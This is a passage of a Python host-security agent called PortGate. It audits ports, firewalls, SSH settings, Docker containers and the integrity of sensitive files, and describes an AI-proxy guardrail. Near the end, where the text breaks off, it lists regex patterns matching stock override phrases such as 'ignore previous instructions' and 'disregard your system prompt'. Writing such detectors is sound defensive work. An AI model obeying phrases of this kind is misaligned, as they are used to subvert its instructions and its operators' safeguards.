#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""PortGate agent.

Zero third-party dependencies. Reads /opt/portgate/config.json by default.

    python3 /opt/portgate/agent.py --mode server
    python3 /opt/portgate/agent.py --mode ai-proxy
    python3 /opt/portgate/agent.py --mode malware
    python3 /opt/portgate/agent.py --mode all

Server mode collects one host snapshot and POSTs it to
{api_url}/api/v1/heartbeat with Authorization: Bearer {api_token}.
AI-proxy mode is a threaded guardrail on http://127.0.0.1:8787 for
OpenAI /v1/chat/completions and Anthropic /v1/messages. It blocks injection
patterns, redacts secrets, enforces local quotas, and posts aggregate
telemetry to {api_url}/api/v1/ai-telemetry. Raw prompts are never sent.
Malware mode scans web roots incrementally and inspects /proc. It POSTs
rule IDs, hashes, owners, and short snippets to
{api_url}/api/v1/malware-scan. Full file contents are never sent.
"""

import argparse
import glob
import hashlib
import json
import math
import os
import re
import socket
import sqlite3
import ssl
import stat
import subprocess
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

CONFIG_PATH = "/opt/portgate/config.json"
HEARTBEAT_PATH = "/api/v1/heartbeat"
AI_TELEMETRY_PATH = "/api/v1/ai-telemetry"
PROXY_HOST = "127.0.0.1"
PROXY_PORT = 8787
PROXY_STATE_DB = "/opt/portgate/proxy_state.db"
MALWARE_SCAN_PATH = "/api/v1/malware-scan"
MALWARE_STATE_DB = "/opt/portgate/malware_state.db"
QUARANTINE_DIR = "/opt/portgate/quarantine"
PROMPT_LOOP_LIMIT = 10
PROMPT_LOOP_WINDOW = 60
AI_PORTS = (11434, 8000, 6333, 8888)
HASH_PATHS = (
    "/etc/passwd",
    "/etc/group",
    "/etc/ssh/sshd_config",
    "/etc/crontab",
    "/root/.ssh/authorized_keys",
    "/etc/sudoers",
    "/etc/doas.conf",
    "/etc/ld.so.preload",
)
WEB_PROCESSES = ("nginx", "caddy", "apache2", "httpd")
SSH_CONFIG = "/etc/ssh/sshd_config"
AUTH_LOGS = ("/var/log/auth.log", "/var/log/secure")
SSH_FAIL_LOGS = ("/var/log/auth.log", "/var/log/secure", "/var/log/messages")
SYSLOG_STAMP = re.compile(r"^([A-Z][a-z]{2})\s+(\d{1,2})\s+(\d{2}:\d{2}:\d{2})")
# rsyslog on Ubuntu 24.04+ and journalctl -o short-iso: 2026-12-03T10:45:12.123456+01:00
ISO_STAMP = re.compile(r"^(\d{4}-\d{2}-\d{2})[T ](\d{2}:\d{2}:\d{2})(?:[.,]\d+)?(Z|[+-]\d{2}:?\d{2})?")
FAILED_FROM = re.compile(r"\bfrom\s+([0-9A-Fa-f:.]+)")
IPTABLES_POLICY = re.compile(r"policy\s+([A-Za-z]+)")
WILDCARD_ADDRESSES = {"0.0.0.0", "::", "::0", "*", "::ffff:0.0.0.0"}
MAX_PROXY_BODY = 32 * 1024 * 1024
HOP_HEADERS = {
    "connection",
    "keep-alive",
    "proxy-authenticate",
    "proxy-authorization",
    "te",
    "trailers",
    "transfer-encoding",
    "upgrade",
    "content-length",
    "host",
}

SS_LINE = re.compile(
    r"^(?P<protocol>\S+)\s+"
    r"(?P<state>\S+)\s+"
    r"\d+\s+\d+\s+"
    r"(?P<local>\S+)\s+"
    r"(?P<peer>\S+)"
    r"(?:\s+(?P<process>.+))?$"
)
PROCESS_NAME = re.compile(r'\("([^"]+)"')
FAILED_LOGIN = re.compile(
    r"Failed password|Failed publickey|authentication failure|Invalid user",
    re.IGNORECASE,
)
ACCEPTED_LOGIN = re.compile(
    r"Accepted\s+(?:publickey|password)\s+for\s+\S+\s+from\s+([0-9A-Fa-f:.]+)",
    re.IGNORECASE,
)
UFW_STATUS = re.compile(r"Status:\s*(\S+)", re.IGNORECASE)


# --- config -----------------------------------------------------------------

def load_config(path):
    try:
        with open(path, encoding="utf-8") as handle:
            data = json.load(handle)
    except FileNotFoundError:
        raise SystemExit(f"config not found: {path}") from None
    except json.JSONDecodeError as exc:
        raise SystemExit(f"invalid config json: {exc}") from None
    if not isinstance(data, dict):
        raise SystemExit("config must be a JSON object")
    return data


def api_settings(config):
    api_url = str(config.get("api_url") or "").strip().rstrip("/")
    api_token = str(config.get("api_token") or "").strip()
    if not api_url.startswith(("http://", "https://")):
        raise SystemExit("api_url must start with http:// or https://")
    if not api_token or any(char in api_token for char in "\r\n"):
        raise SystemExit("api_token is missing or invalid")
    return api_url, api_token


def _http_url(value, name, required):
    text = str(value or "").strip().rstrip("/")
    if not text:
        if required:
            raise SystemExit(f"{name} must be an http or https URL")
        return ""
    if not text.startswith(("http://", "https://")):
        raise SystemExit(f"{name} must be an http or https URL")
    return text


def _nonnegative_int(value, name, default):
    if value is None or value == "":
        return default
    try:
        number = int(value)
    except (TypeError, ValueError):
        raise SystemExit(f"{name} must be an integer") from None
    if number < 0:
        raise SystemExit(f"{name} must be zero or greater")
    return number


def ai_proxy_settings(config):
    raw = config.get("ai_proxy")
    if not isinstance(raw, dict):
        raise SystemExit("ai-proxy mode requires an ai_proxy object in config.json")

    interval = _nonnegative_int(
        raw.get("telemetry_interval_seconds"),
        "ai_proxy.telemetry_interval_seconds",
        60,
    )
    if interval != 0 and interval < 5:
        raise SystemExit("ai_proxy.telemetry_interval_seconds must be 0 or at least 5")
    timeout = _nonnegative_int(raw.get("timeout_seconds"), "ai_proxy.timeout_seconds", 30)
    if timeout < 1:
        raise SystemExit("ai_proxy.timeout_seconds must be at least 1")

    return {
        "upstream": _http_url(raw.get("upstream"), "ai_proxy.upstream", True),
        "fallback_upstream": _http_url(
            raw.get("fallback_upstream"),
            "ai_proxy.fallback_upstream",
            False,
        ),
        "fallback_model": str(raw.get("fallback_model") or "").strip(),
        "daily_request_cap": _nonnegative_int(
            raw.get("daily_request_cap"),
            "ai_proxy.daily_request_cap",
            1000,
        ),
        "daily_token_cap": _nonnegative_int(
            raw.get("daily_token_cap"),
            "ai_proxy.daily_token_cap",
            100000,
        ),
        # The same prompt this many times in 60 seconds is treated as a runaway loop. 0 turns it off.
        "max_identical_prompts_per_min": _nonnegative_int(
            raw.get("max_identical_prompts_per_min"),
            "ai_proxy.max_identical_prompts_per_min",
            PROMPT_LOOP_LIMIT,
        ),
        "telemetry_interval_seconds": interval,
        "timeout_seconds": timeout,
        "state_db": str(raw.get("state_db") or PROXY_STATE_DB),
        "insecure_upstream": bool(raw.get("insecure_upstream") or False),
    }


# --- commands ---------------------------------------------------------------

def run_cmd(args, timeout=20):
    try:
        completed = subprocess.run(
            args,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            check=False,
        )
    except FileNotFoundError:
        return 127, "", "command not found"
    except subprocess.TimeoutExpired as exc:
        stdout = exc.stdout or ""
        if isinstance(stdout, bytes):
            stdout = stdout.decode("utf-8", "replace")
        return 124, stdout, "timeout"
    return completed.returncode, completed.stdout or "", completed.stderr or ""


def command_missing(code, stderr):
    text = (stderr or "").lower()
    return code == 127 or "not found" in text or "no such file" in text


# --- server collectors ------------------------------------------------------

def read_os_version():
    pretty = None
    try:
        with open("/etc/os-release", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, value = line.split("=", 1)
                if key == "PRETTY_NAME":
                    pretty = value.strip().strip('"').strip("'")
                    break
    except OSError:
        pretty = None
    if pretty:
        return pretty
    code, stdout, _stderr = run_cmd(["uname", "-sr"])
    if code == 0 and stdout.strip():
        return stdout.strip()
    return None


def _usable_ip(token):
    text = (token or "").strip()
    if not text or text == "127.0.0.1" or text.startswith("::") or text.lower().startswith("fe80:"):
        return False
    return True


def primary_ip():
    code, stdout, _stderr = run_cmd(["hostname", "-I"])
    if code == 0:
        for token in stdout.split():
            if _usable_ip(token):
                return token
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.connect(("1.1.1.1", 80))
            address = probe.getsockname()[0]
        finally:
            probe.close()
    except OSError:
        address = ""
    if _usable_ip(address):
        return address
    return None


def is_wildcard(address):
    normalized = (address or "").strip().strip("[]").lower()
    return normalized in WILDCARD_ADDRESSES


def split_endpoint(local):
    if local.startswith("["):
        end = local.find("]")
        if end == -1:
            return local, None
        address = local[1:end]
        port_text = local[end + 1 :].lstrip(":")
    else:
        address, separator, port_text = local.rpartition(":")
        if not separator:
            return local, None
    if not port_text.isdigit():
        return address, None
    return address, int(port_text)


def process_name(raw):
    if not raw:
        return None
    match = PROCESS_NAME.search(raw)
    if match:
        return match.group(1)
    return raw.strip() or None


def parse_listening_ports(text):
    ports = []
    for line in text.splitlines():
        match = SS_LINE.match(line.strip())
        if not match:
            continue
        address, port = split_endpoint(match.group("local"))
        ports.append(
            {
                "protocol": match.group("protocol"),
                "state": match.group("state"),
                "address": address,
                "port": port,
                "process": process_name(match.group("process")),
                "public": is_wildcard(address),
            }
        )
    return ports


NETSTAT_LINE = re.compile(
    r"^(?P<protocol>tcp6|udp6|tcp|udp)\s+"
    r"\d+\s+\d+\s+"
    r"(?P<local>\S+)\s+"
    r"\S+\s+"
    r"(?:(?P<state>LISTEN|UNCONN)\s+)?"
    r"(?P<process>\S+)?$",
    re.IGNORECASE,
)


def parse_netstat_ports(text):
    """BusyBox netstat -lntup. Alpine has this and does not ship ss."""
    ports = []
    for line in text.splitlines():
        match = NETSTAT_LINE.match(line.strip())
        if not match:
            continue
        protocol = match.group("protocol").lower()
        if protocol.endswith("6"):
            protocol = protocol[:-1]
        address, port = split_endpoint(match.group("local"))
        process = match.group("process") or ""
        if "/" in process:
            process = process.split("/", 1)[1]
        if process in {"", "-"}:
            process = None
        ports.append(
            {
                "protocol": protocol,
                "state": (match.group("state") or "").upper(),
                "address": address,
                "port": port,
                "process": process,
                "public": is_wildcard(address),
            }
        )
    return ports


def collect_listening_ports():
    code, stdout, stderr = run_cmd(["ss", "-tulpnH"])
    if not command_missing(code, stderr):
        if code != 0 and not stdout.strip():
            return [], (stderr or "ss failed").strip()[:500]
        return parse_listening_ports(stdout), None
    code, stdout, stderr = run_cmd(["netstat", "-lntup"])
    if command_missing(code, stderr):
        return [], "ss and netstat not found"
    if code != 0 and not stdout.strip():
        return [], (stderr or "netstat failed").strip()[:500]
    return parse_netstat_ports(stdout), None


def iptables_is_active(text, policy):
    if policy in {"DROP", "REJECT"}:
        return True
    for line in (text or "").splitlines():
        if line.startswith("Chain "):
            continue
        if re.search(r"\b(DROP|REJECT)\b", line, re.I):
            return True
    return False


def collect_iptables():
    code, stdout, stderr = run_cmd(["iptables", "-L", "INPUT", "-n"])
    if command_missing(code, stderr):
        return {"available": False, "active": None, "status": "not_installed", "policy": None}
    match = IPTABLES_POLICY.search(stdout or "")
    policy = match.group(1).upper() if match else None
    if policy is None:
        return {"available": True, "active": None, "status": "unknown", "policy": None}
    active = iptables_is_active(stdout or "", policy)
    return {
        "available": True,
        "active": active,
        "status": "active" if active else "inactive",
        "policy": policy,
    }


def collect_nft():
    code, stdout, stderr = run_cmd(["nft", "list", "ruleset"])
    if command_missing(code, stderr):
        return {"available": False, "active": None, "status": "not_installed"}
    text = stdout or ""
    if not text.strip():
        return {"available": True, "active": False, "status": "inactive"}
    lowered = text.lower()
    active = "policy drop" in lowered or "policy reject" in lowered or bool(re.search(r"\b(drop|reject)\b", lowered))
    return {"available": True, "active": active, "status": "active" if active else "inactive"}


def summarize_firewall(firewall):
    """ufw first. Alpine has no ufw, so iptables policy/drop rules and nft follow."""
    ufw = firewall.get("ufw") or {}
    if ufw.get("available") and ufw.get("active") is True:
        return {"active": True, "source": "ufw", "status": "Active (ufw)"}
    if ufw.get("available") and ufw.get("active") is False:
        return {"active": False, "source": "ufw", "status": "Inactive"}
    firewalld = firewall.get("firewalld") or {}
    if firewalld.get("available") and firewalld.get("active") is True:
        return {"active": True, "source": "firewalld", "status": "Active (firewalld)"}
    iptables = firewall.get("iptables") or {}
    if iptables.get("available") and iptables.get("active") is True:
        return {"active": True, "source": "iptables", "status": "Active (iptables)"}
    nft = firewall.get("nft") or {}
    if nft.get("available") and nft.get("active") is True:
        return {"active": True, "source": "nft", "status": "Active (nft)"}
    return {"active": False, "source": None, "status": "Inactive"}


def collect_firewall():
    return {
        "ufw": collect_ufw(),
        "firewalld": collect_firewalld(),
        "iptables": collect_iptables(),
        "nft": collect_nft(),
    }


def collect_ufw():
    code, stdout, stderr = run_cmd(["ufw", "status"])
    if command_missing(code, stderr):
        return {"available": False, "active": None, "status": "not_installed"}
    detail = (stdout or stderr).strip()[:2000]
    match = UFW_STATUS.search(stdout or "")
    if not match:
        return {"available": True, "active": None, "status": "unknown", "detail": detail}
    state = match.group(1).lower()
    return {
        "available": True,
        "active": state == "active",
        "status": state,
        "detail": detail,
    }


def collect_firewalld():
    code, stdout, stderr = run_cmd(["firewall-cmd", "--state"])
    combined = f"{stdout}\n{stderr}".lower()
    if command_missing(code, stderr):
        return {"available": False, "active": None, "status": "not_installed"}
    if "running" in combined and "not running" not in combined:
        active = True
        status = "running"
    elif "not running" in combined:
        active = False
        status = "not_running"
    else:
        active = None
        status = "unknown"
    return {
        "available": True,
        "active": active,
        "status": status,
        "detail": (stdout or stderr).strip()[:2000],
    }


def parse_sshd_config(text):
    """sshd uses the first global value for each keyword."""
    found = {}
    for line in text.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        if stripped.lower().startswith("match ") or stripped.lower().startswith("match\t"):
            break
        parts = stripped.split(None, 1)
        if len(parts) != 2:
            continue
        key = parts[0].lower()
        if key in found:
            continue
        found[key] = parts[1].strip().strip('"').strip("'")
    return {
        "permit_root_login": found.get("permitrootlogin"),
        "password_authentication": found.get("passwordauthentication"),
    }


def read_tail(path, max_bytes=1024 * 1024):
    with open(path, "rb") as handle:
        handle.seek(0, os.SEEK_END)
        size = handle.tell()
        start = max(0, size - max_bytes)
        handle.seek(start)
        data = handle.read()
    text = data.decode("utf-8", "replace")
    if start > 0:
        newline = text.find("\n")
        if newline != -1:
            text = text[newline + 1 :]
    return text


def collect_failed_logins():
    source = None
    for path in AUTH_LOGS:
        if os.path.isfile(path):
            source = path
            break
    if source is None:
        return {"source": None, "count": 0, "recent": []}
    try:
        text = read_tail(source)
    except OSError as exc:
        return {"source": source, "count": 0, "recent": [], "error": str(exc)}
    matched = [line.strip()[:300] for line in text.splitlines() if FAILED_LOGIN.search(line)]
    return {
        "source": source,
        "count": len(matched),
        "recent": matched[-20:],
        "window": "last_1mib",
    }


def iter_sshd_lines(path, depth=0):
    try:
        with open(path, encoding="utf-8", errors="replace") as handle:
            lines = handle.read().splitlines()
    except OSError:
        return
    directory = os.path.dirname(path) or "/etc/ssh"
    for line in lines:
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        if stripped.lower().startswith("include ") and depth < 3:
            pattern = stripped.split(None, 1)[1].strip().strip('"').strip("'")
            if not os.path.isabs(pattern):
                pattern = os.path.join(directory, pattern)
            for child in sorted(glob.glob(pattern)):
                yield from iter_sshd_lines(child, depth + 1)
            continue
        yield stripped


def effective_ssh(path):
    """OpenSSH defaults: PermitRootLogin is not yes, PasswordAuthentication is yes."""
    present = os.path.isfile(path)
    found = {}
    if present:
        for stripped in iter_sshd_lines(path):
            lowered = stripped.lower()
            if lowered.startswith("match ") or lowered.startswith("match\t"):
                break
            parts = stripped.split(None, 1)
            if len(parts) != 2:
                continue
            key = parts[0].lower()
            if key in found:
                continue
            found[key] = parts[1].strip().strip('"').strip("'")
    if not present:
        root = None
        password = None
        port = None
    else:
        root = (found.get("permitrootlogin") or "prohibit-password").lower()
        password = "no" if (found.get("passwordauthentication") or "yes").lower() == "no" else "yes"
        try:
            port = int(found.get("port") or "22")
        except ValueError:
            port = 22
    return {
        "permit_root_login": root,
        "password_authentication": password,
        "port": port,
        "authorized_keys_count": count_authorized_keys(),
        "config_present": present,
    }


def count_authorized_keys():
    path = "/root/.ssh/authorized_keys"
    try:
        with open(path, encoding="utf-8", errors="replace") as handle:
            lines = handle.read().splitlines()
    except OSError:
        return 0
    return sum(1 for line in lines if line.strip() and not line.strip().startswith("#"))


def parse_syslog_time(line, now):
    """Local naive time of a log line, for both classic syslog and ISO 8601 stamps."""
    iso = ISO_STAMP.match(line)
    if iso:
        offset = iso.group(3)
        text = f"{iso.group(1)}T{iso.group(2)}"
        try:
            if offset:
                if offset == "Z":
                    offset = "+00:00"
                elif ":" not in offset:
                    offset = offset[:3] + ":" + offset[3:]
                return datetime.fromisoformat(text + offset).astimezone().replace(tzinfo=None)
            return datetime.fromisoformat(text)
        except ValueError:
            return None
    match = SYSLOG_STAMP.match(line)
    if not match:
        return None
    try:
        stamp = datetime.strptime(
            f"{match.group(1)} {int(match.group(2))} {match.group(3)} {now.year}",
            "%b %d %H:%M:%S %Y",
        )
    except ValueError:
        return None
    if stamp > now + timedelta(minutes=5):
        stamp = stamp.replace(year=now.year - 1)
    return stamp


def ssh_log_text():
    """Last day of SSH log lines: the log file if there is one, otherwise the systemd journal.

    Returns (source, text, error)."""
    for path in SSH_FAIL_LOGS:
        if os.path.isfile(path):
            try:
                return path, read_tail(path, 8 * 1024 * 1024), None
            except OSError as exc:
                return path, "", str(exc)
    code, out, err = run_cmd(
        ["journalctl", "-t", "sshd", "-t", "sshd-session", "--since", "24 hours ago",
         "-o", "short-iso", "--no-pager", "-q"],
        timeout=30,
    )
    if code == 0:
        return "journald", out, None
    return None, "", (err.strip() or None) if code != 127 else None


def collect_ssh_failed_24h():
    source, text, error = ssh_log_text()
    empty = {"count": 0, "top_ip": None, "top_ip_count": 0, "source": source, "window_hours": 24}
    if error:
        empty["error"] = error
    if source is None or error:
        return empty
    now = datetime.now()
    cutoff = now - timedelta(hours=24)
    counts = {}
    total = 0
    for line in text.splitlines():
        if not FAILED_LOGIN.search(line):
            continue
        stamp = parse_syslog_time(line, now)
        if stamp is None or stamp < cutoff:
            continue
        total += 1
        ip_match = FAILED_FROM.search(line)
        if not ip_match:
            continue
        ip = ip_match.group(1)
        counts[ip] = counts.get(ip, 0) + 1
    top_ip = None
    top_count = 0
    for ip, count in counts.items():
        if count > top_count:
            top_ip = ip
            top_count = count
    return {
        "count": total,
        "top_ip": top_ip,
        "top_ip_count": top_count,
        "source": source,
        "window_hours": 24,
    }


def collect_accepted_ips():
    source, text, error = ssh_log_text()
    if source is None or error:
        return []
    now = datetime.now()
    cutoff = now - timedelta(hours=24)
    found = []
    seen = set()
    for line in reversed(text.splitlines()):
        match = ACCEPTED_LOGIN.search(line)
        if not match:
            continue
        stamp = parse_syslog_time(line, now)
        if stamp is None or stamp < cutoff:
            continue
        ip = match.group(1)
        if ip in seen:
            continue
        seen.add(ip)
        found.append(ip)
        if len(found) >= 20:
            break
    found.reverse()
    return found


def directory_fingerprint(path):
    if not os.path.isdir(path):
        return None
    try:
        names = sorted(os.listdir(path))
    except OSError:
        return None
    rows = []
    for name in names:
        if name.startswith("."):
            continue
        full = os.path.join(path, name)
        try:
            info = os.stat(full)
        except OSError:
            continue
        rows.append(f"{name}:{int(info.st_mtime)}:{info.st_size}")
    if not rows:
        return None
    return hashlib.sha256("\n".join(rows).encode("utf-8")).hexdigest()


def collect_system_vitals():
    cpu = None
    try:
        with open("/proc/loadavg", encoding="utf-8", errors="replace") as handle:
            load = float(handle.read().split()[0])
        cpu = round(load / (os.cpu_count() or 1) * 100, 1)
    except (OSError, ValueError, IndexError):
        cpu = None
    ram_used = None
    ram_total = None
    try:
        info = {}
        with open("/proc/meminfo", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                key, _, rest = line.partition(":")
                parts = rest.strip().split()
                if parts and parts[0].isdigit():
                    info[key] = int(parts[0])
        total = info.get("MemTotal")
        available = info.get("MemAvailable")
        if total:
            ram_total = int(round(total / 1024))
            if available is not None:
                ram_used = int(round((total - available) / 1024))
    except OSError:
        pass
    uptime = None
    try:
        with open("/proc/uptime", encoding="utf-8", errors="replace") as handle:
            uptime = int(float(handle.read().split()[0]))
    except (OSError, ValueError, IndexError):
        uptime = None
    return {
        "cpu_load_percent": cpu,
        "ram_used_mb": ram_used,
        "ram_total_mb": ram_total,
        "disk_used_percent": disk_usage_percent(),
        "uptime_seconds": uptime,
    }


def collect_ssh():
    posture = effective_ssh(SSH_CONFIG)
    result = {
        "config_present": posture["config_present"],
        "permit_root_login": posture["permit_root_login"],
        "password_authentication": posture["password_authentication"],
        "failed_logins": collect_failed_logins(),
    }
    return result


def parse_docker_ps(text):
    stripped = text.strip()
    if not stripped:
        return []
    if stripped.startswith("["):
        data = json.loads(stripped)
        if isinstance(data, list):
            return [row for row in data if isinstance(row, dict)]
        return []
    rows = []
    for line in stripped.splitlines():
        line = line.strip()
        if not line:
            continue
        row = json.loads(line)
        if isinstance(row, dict):
            rows.append(row)
    return rows


def docker_sock_mounted(row, inspected):
    if "docker.sock" in str(row.get("Mounts") or ""):
        return True
    if not inspected:
        return False
    for mount in inspected.get("Mounts") or []:
        if not isinstance(mount, dict):
            continue
        source = str(mount.get("Source") or "")
        destination = str(mount.get("Destination") or "")
        if "docker.sock" in source or "docker.sock" in destination:
            return True
    binds = ((inspected.get("HostConfig") or {}).get("Binds")) or []
    return any("docker.sock" in str(bind) for bind in binds)


def docker_public_bind(row, inspected):
    ports = str(row.get("Ports") or "")
    if re.search(r"(?:^|[\s,])(?:\*|0\.0\.0\.0|\[::\]|:::)\:", ports):
        return True
    published = ((inspected or {}).get("NetworkSettings") or {}).get("Ports") or {}
    if not isinstance(published, dict):
        return False
    for bindings in published.values():
        if not bindings:
            continue
        for binding in bindings:
            if not isinstance(binding, dict):
                continue
            host_ip = str(binding.get("HostIp") or "")
            if is_wildcard(host_ip) or host_ip == "":
                return True
    return False


def match_inspect(container_id, inspected):
    for item in inspected:
        full = str(item.get("Id") or "")
        if full.startswith(container_id) or container_id.startswith(full[:12]):
            return item
    return None


def docker_ps_rows():
    last_error = "docker ps failed"
    for args in (
        ["docker", "ps", "--format", "json"],
        ["docker", "ps", "--format", "{{json .}}"],
    ):
        code, stdout, stderr = run_cmd(args, timeout=30)
        if command_missing(code, stderr) and not stdout.strip():
            return False, "docker not found", []
        if code != 0 and not stdout.strip():
            last_error = (stderr or last_error).strip()[:500]
            continue
        try:
            return True, None, parse_docker_ps(stdout)
        except json.JSONDecodeError:
            last_error = "docker ps did not return json"
    return True, last_error, []


def inspect_containers(ids):
    inspected = []
    for offset in range(0, len(ids), 50):
        batch = ids[offset : offset + 50]
        code, stdout, _stderr = run_cmd(["docker", "inspect", *batch], timeout=30)
        if code != 0 or not stdout.strip():
            continue
        try:
            payload = json.loads(stdout)
        except json.JSONDecodeError:
            continue
        if isinstance(payload, list):
            inspected.extend(item for item in payload if isinstance(item, dict))
    return inspected


def collect_docker():
    available, error, rows = docker_ps_rows()
    if error or not available:
        return {"available": available, "error": error, "containers": []}

    ids = [str(row.get("ID") or row.get("Id") or "") for row in rows]
    ids = [container_id for container_id in ids if container_id]
    inspected = inspect_containers(ids) if ids else []

    containers = []
    for row in rows:
        container_id = str(row.get("ID") or row.get("Id") or "")
        details = match_inspect(container_id, inspected) if container_id else None
        privileged = None
        if details is not None:
            privileged = bool((details.get("HostConfig") or {}).get("Privileged"))
        name = str(row.get("Names") or row.get("Name") or "").lstrip("/")
        containers.append(
            {
                "id": container_id,
                "name": name,
                "image": row.get("Image"),
                "ports": row.get("Ports") or "",
                "public_bind": docker_public_bind(row, details),
                "privileged": privileged,
                "docker_sock_mounted": docker_sock_mounted(row, details),
            }
        )
    return {"available": True, "error": None, "containers": containers}


def disk_usage_percent():
    statvfs = getattr(os, "statvfs", None)
    if statvfs is None:
        return None
    try:
        stats = statvfs("/")
    except OSError:
        return None
    if not stats.f_blocks:
        return None
    used = stats.f_blocks - stats.f_bavail
    return round(used * 100 / stats.f_blocks, 1)


def hash_file(path):
    try:
        mtime = int(os.stat(path).st_mtime)
        digest = hashlib.sha256()
        with open(path, "rb") as handle:
            while True:
                chunk = handle.read(65536)
                if not chunk:
                    break
                digest.update(chunk)
    except OSError as exc:
        return None, None, str(exc)
    return digest.hexdigest(), mtime, None


def collect_file_hashes():
    hashes = {}
    mtimes = {}
    errors = {}
    for path in HASH_PATHS:
        digest, mtime, error = hash_file(path)
        hashes[path] = digest
        if mtime is not None:
            mtimes[path] = mtime
        if error:
            errors[path] = error
    for path in ("/etc/cron.d", "/etc/systemd/system"):
        digest = directory_fingerprint(path)
        if digest:
            hashes[path] = digest
    return hashes, mtimes, errors


def exposed_ai_ports(ports):
    return [entry for entry in ports if entry.get("port") in AI_PORTS]


def build_issues(snapshot):
    issues = []
    for entry in snapshot["listening_ports"]:
        if entry.get("port") in AI_PORTS or entry.get("port") == 22:
            continue
        process = str(entry.get("process") or "").lower()
        if entry.get("port") in (80, 443) and any(name in process for name in WEB_PROCESSES):
            continue
        if entry.get("public") and entry.get("port") is not None:
            issues.append(
                {
                    "module": "server",
                    "severity": "warning",
                    "check_type": "public_bind",
                    "title": f"Port {entry['port']}/{entry['protocol']} is bound to {entry['address']}",
                    "details": entry,
                }
            )
    ssh = snapshot["ssh"]
    if str(ssh.get("permit_root_login") or "").lower() == "yes":
        issues.append(
            {
                "module": "server",
                "severity": "critical",
                "check_type": "ssh_permit_root_login",
                "title": "SSH permits root login",
                "details": {"permit_root_login": ssh.get("permit_root_login")},
            }
        )
    if str(ssh.get("password_authentication") or "").lower() == "yes":
        issues.append(
            {
                "module": "server",
                "severity": "warning",
                "check_type": "ssh_password_authentication",
                "title": "SSH password authentication is enabled",
                "details": {"password_authentication": ssh.get("password_authentication")},
            }
        )
    failed = ssh.get("failed_logins") or {}
    if failed.get("count"):
        issues.append(
            {
                "module": "server",
                "severity": "warning",
                "check_type": "ssh_failed_login",
                "title": f"{failed['count']} failed SSH login(s) in the scanned log window",
                "details": {
                    "source": failed.get("source"),
                    "count": failed.get("count"),
                },
            }
        )
    for container in snapshot["docker"].get("containers") or []:
        label = container.get("name") or container.get("id") or "container"
        if container.get("public_bind"):
            issues.append(
                {
                    "module": "docker",
                    "severity": "warning",
                    "check_type": "docker_public_bind",
                    "title": f"Container {label} publishes a port on 0.0.0.0 or ::",
                    "details": {
                        "id": container.get("id"),
                        "name": container.get("name"),
                        "ports": container.get("ports"),
                    },
                }
            )
        if container.get("privileged"):
            issues.append(
                {
                    "module": "docker",
                    "severity": "critical",
                    "check_type": "docker_privileged",
                    "title": f"Container {label} is privileged",
                    "details": {"id": container.get("id"), "name": container.get("name")},
                }
            )
        if container.get("docker_sock_mounted"):
            issues.append(
                {
                    "module": "docker",
                    "severity": "critical",
                    "check_type": "docker_sock",
                    "title": f"Container {label} mounts docker.sock",
                    "details": {"id": container.get("id"), "name": container.get("name")},
                }
            )
    for entry in snapshot["exposed_ai_ports"]:
        if not entry.get("public"):
            continue
        issues.append(
            {
                "module": "ai_proxy",
                "severity": "critical",
                "check_type": "exposed_ai_port",
                "title": f"Local AI/vector port {entry['port']} is bound to {entry['address']}",
                "details": entry,
            }
        )
    return issues


def build_snapshot():
    ports, ports_error = collect_listening_ports()
    hashes, mtimes, hash_errors = collect_file_hashes()
    firewall = collect_firewall()
    ssh = collect_ssh()
    posture = effective_ssh(SSH_CONFIG)
    snapshot = {
        "hostname": socket.gethostname(),
        "ip_address": primary_ip(),
        "os_version": read_os_version(),
        "listening_ports": ports,
        "firewall": firewall,
        "firewall_status": summarize_firewall(firewall),
        "ssh": ssh,
        "ssh_posture": posture,
        "ssh_failed_24h": collect_ssh_failed_24h(),
        "ssh_accepted_ips": collect_accepted_ips(),
        "system_vitals": collect_system_vitals(),
        "docker": collect_docker(),
        "exposed_ai_ports": exposed_ai_ports(ports),
        "disk_usage_percent": disk_usage_percent(),
        "file_hashes": hashes,
        "file_mtimes": mtimes,
    }
    if ports_error:
        snapshot["listening_ports_error"] = ports_error
    if hash_errors:
        snapshot["file_hash_errors"] = hash_errors
    snapshot["issues"] = build_issues(snapshot)
    return snapshot


# --- heartbeat --------------------------------------------------------------

class _RejectRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        raise SystemExit(f"heartbeat redirect refused: {code} {newurl}")


def post_heartbeat(config, snapshot):
    api_url, api_token = api_settings(config)
    url = api_url + HEARTBEAT_PATH
    payload = json.dumps(snapshot).encode("utf-8")
    request = urllib.request.Request(
        url,
        data=payload,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {api_token}",
            "User-Agent": "portgate-agent",
        },
        method="POST",
    )
    opener = urllib.request.build_opener(_RejectRedirect)
    try:
        with opener.open(request, timeout=30) as response:
            response.read()
            print(f"heartbeat posted {response.status} {url}")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")[:500]
        raise SystemExit(f"heartbeat failed: HTTP {exc.code} {body}") from None
    except urllib.error.URLError as exc:
        raise SystemExit(f"heartbeat failed: {exc.reason} for {url}") from None


# --- ai proxy ---------------------------------------------------------------

GUARDED_PATHS = {"/v1/chat/completions", "/v1/messages", "/v1/responses", "/v1/completions"}
TEXT_KEYS = {"content", "text", "system", "prompt", "input"}
INJECTION_PATTERNS = (
    re.compile(
        r"ignore\s+(?:all\s+|any\s+)?(?:previous|prior|above|earlier)\s+"
        r"(?:instructions|prompts|rules|directives)",
        re.IGNORECASE,
    ),
    re.compile(
        r"disregard\s+(?:your\s+|the\s+|all\s+)?(?:system\s+|previous\s+|prior\s+)?"
        r"(?:prompt|instructions|rules)",
        re.IGNORECASE,
    ),
    re.compile(
        r"forget\s+(?:all\s+)?(?:your\s+)?(?:previous|prior)\s+"
        r"(?:instructions|rules|prompts)",
        re.IGNORECASE,
    ),
